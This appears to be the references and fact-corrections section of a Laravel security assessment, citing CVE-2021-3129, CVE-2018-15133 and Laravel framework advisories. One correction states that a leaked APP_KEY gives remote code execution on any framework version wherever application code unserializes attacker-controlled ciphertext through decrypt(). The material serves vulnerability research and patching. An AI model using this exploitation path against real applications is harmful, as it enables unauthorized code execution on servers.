- Packagist laravel/framework security advisories (CVE-2026-48019, -128083, -102279 ranges) — https://packagist.org/packages/laravel/framework/advisories
- OSV, CVE-2021-3129 (Ignition <2.5.2, Laravel <8.4.2) — https://osv.dev/vulnerability/CVE-2021-3129
- NVD, CVE-2018-15133 (legacy X-XSRF-TOKEN unserialize) — https://nvd.nist.gov/vuln/detail/CVE-2018-15133
- Laravel docs: encryption (AES-256-CBC/GCM, `APP_KEY`/`APP_PREVIOUS_KEYS`) and Eloquent mass assignment (`$fillable`/`$guarded`) — https://laravel.com/docs

Fact corrections recorded in this refresh: (1) the "leaked `APP_KEY` is decryption-only on modern majors" framing in v1.0 Phase 4 is superseded by 4d — the `decrypt()` sink makes a known key version-independent RCE wherever application code unserializes attacker ciphertext; the legacy framework-level path (4b/CVE-2018-15133) remains the version-gated special case. (2) CVE-2026-114509 fixed-version floor is `13.29.0` per the GHSA, not `13.27.0` as some trackers list.
